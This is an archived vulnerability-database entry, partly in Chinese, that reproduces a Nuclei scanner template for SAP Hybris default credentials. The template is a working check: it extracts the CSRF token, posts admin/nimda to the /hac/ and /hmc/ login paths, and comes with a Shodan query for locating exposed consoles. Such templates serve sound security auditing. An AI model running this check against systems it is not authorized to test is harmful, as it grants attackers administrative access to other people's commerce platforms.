---
title: 'hybris-default-login: Hybris - Default Login'
cve: ''
severity: 高危
type: ''
vendor: sap
product: Hybris
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hybris/hybris-default-login.yaml
biupoc_url: https://poc.biu.life/ti/6NvWW8MgXGxgdRBKvXMVp0Rq1fjQ6w35yjhHfe-wnRmREMRaQqm_F3ssIETdIXJ009Ox-jyzxRxeOQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/hybris/hybris-default-login.yaml
- https://s4e.io/tools/hybris-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://community.sap.com/t5/crm-and-cx-q-a/what-is-default-user-name-and-password-for-hybris-server/qaq-p/11808621
- https://www.runhybris.com/2017/10/25/sap-hybris-access-hac/
- http://javainsimpleway.com/how-to-change-admin-password-in-hybris/
- https://www.helphybris.com/2019/11/hybris-solr-default-username-password.html
---

# hybris-default-login: Hybris - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6NvWW8MgXGxgdRBKvXMVp0Rq1fjQ6w35yjhHfe-wnRmREMRaQqm_F3ssIETdIXJ009Ox-jyzxRxeOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hybris
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hybris contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: hybris-default-login

info:
  name: Hybris - Default Login
  author: princechaddha
  severity: high
  description: Hybris contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:sap:hybris:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    shodan-query: title:"Hybris"
    product: hybris
    vendor: sap
  tags: default-login,hybris,vuln

http:
  - raw:
      - |
        GET {{path}}login HTTP/1.1
        Host: {{Hostname}}
      - |
        POST {{path}}j_spring_security_check HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}login

        j_username={{username}}&j_password={{password}}&_csrf={{csrftoken}}
      - |
        GET {{path}} HTTP/1.1
        Host: {{Hostname}}

    attack: clusterbomb
    payloads:
      username:
        - admin
      password:
        - nimda

      path:
        - /
        - /hac/
        - /hmc/

    stop-at-first-match: true
    host-redirects: true
    max-redirects: 2

    skip-variables-check: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "hybris administration console"
          - "You're Administrator"
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: csrftoken
        internal: true
        part: body
        group: 1
        regex:
          - '<meta name="_csrf" content="([a-z0-9-]+)" \/>'
# digest: 490a00463044022053026faa0b18d49b126af36b8dcf8229aa4a962338c901e7527fd5b480b99358022063bce2dbbd0505da2041ed0b942d30937b7757777d5211cf2d34f854fa28cf41:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hybris-default-login-hybris-default-login.yaml`](../../pocs/2025/2025_hybris-default-login-hybris-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hybris/hybris-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/hybris/hybris-default-login.yaml
- https://s4e.io/tools/hybris-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://community.sap.com/t5/crm-and-cx-q-a/what-is-default-user-name-and-password-for-hybris-server/qaq-p/11808621
- https://www.runhybris.com/2017/10/25/sap-hybris-access-hac/
- http://javainsimpleway.com/how-to-change-admin-password-in-hybris/
- https://www.helphybris.com/2019/11/hybris-solr-default-username-password.html
